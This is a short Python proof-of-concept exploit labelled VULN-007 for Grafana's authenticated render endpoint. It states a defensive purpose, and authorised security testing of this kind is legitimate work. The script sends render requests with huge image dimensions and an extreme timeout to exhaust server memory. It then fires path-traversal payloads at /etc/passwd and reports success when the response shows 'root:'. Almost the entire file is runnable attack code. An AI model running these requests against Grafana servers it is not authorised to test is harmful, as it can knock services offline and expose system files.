#!/usr/bin/env python3
"""
VULN-007: Grafana Render Endpoint - DoS via Unbounded Parameters
Endpoint: GET /render/* (Authenticated)

The render endpoint accepts width, height, timeout parameters without
bounds checking, allowing memory exhaustion and resource abuse.

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import sys
import time
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def test_render_dos(base_url, auth_token):
    """Test render endpoint for DoS via unbounded parameters"""
    print("=== Grafana Render Endpoint DoS PoC ===\n")

    session = requests.Session()
    session.verify = False

    if auth_token.startswith("glsa_"):
        session.headers["Authorization"] = f"Bearer {auth_token}"
    else:
        session.cookies.set("grafana_session", auth_token)

    # Test 1: Check if render endpoint exists
    print("[*] Test 1: Checking render endpoint availability...")
    r = session.get(f"{base_url}/render/d/test?width=100&height=100&timeout=5")
    print(f"    Response: HTTP {r.status_code}")
    if r.status_code == 500:
        print(f"    [*] Renderer may not be installed (expected for many deployments)")
    elif r.status_code == 200:
        print(f"    [!] Renderer is active!")

    # Test 2: Excessive dimensions (memory exhaustion)
    print("\n[*] Test 2: Testing with excessive dimensions...")
    test_cases = [
        {"width": 10000, "height": 10000, "desc": "Large image (10Kx10K)"},
        {"width": 50000, "height": 50000, "desc": "Very large image (50Kx50K)"},
        {"width": 100, "height": 100, "timeout": 999999, "desc": "Excessive timeout"},
    ]

    for tc in test_cases:
        params = f"width={tc.get('width', 800)}&height={tc.get('height', 600)}"
        if "timeout" in tc:
            params += f"&timeout={tc['timeout']}"

        print(f"\n  Testing: {tc['desc']}")
        print(f"  Params: {params}")

        start = time.time()
        try:
            r = session.get(
                f"{base_url}/render/d/test?{params}",
                timeout=10,  # Client-side timeout for safety
            )
            elapsed = time.time() - start
            print(f"  Response: HTTP {r.status_code} ({elapsed:.2f}s)")
            if r.status_code == 200:
                print(f"  [!] Response size: {len(r.content)} bytes")
        except requests.exceptions.Timeout:
            elapsed = time.time() - start
            print(f"  [!] Request timed out after {elapsed:.2f}s - server may be processing")
        except Exception as e:
            print(f"  [-] Error: {e}")

    # Test 3: Path traversal attempt
    print("\n[*] Test 3: Path traversal in render path...")
    traversal_payloads = [
        "/render/../../etc/passwd",
        "/render/..%2f..%2fetc%2fpasswd",
        "/render/d/../../../etc/passwd",
    ]
    for payload in traversal_payloads:
        r = session.get(f"{base_url}{payload}")
        print(f"  {payload} -> HTTP {r.status_code}")
        if r.status_code == 200 and ("root:" in r.text or "bin:" in r.text):
            print(f"  [!] PATH TRAVERSAL SUCCESSFUL!")


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python3 render_dos.py <grafana_url> <api_key|session>")
        sys.exit(1)

    test_render_dos(sys.argv[1], sys.argv[2])
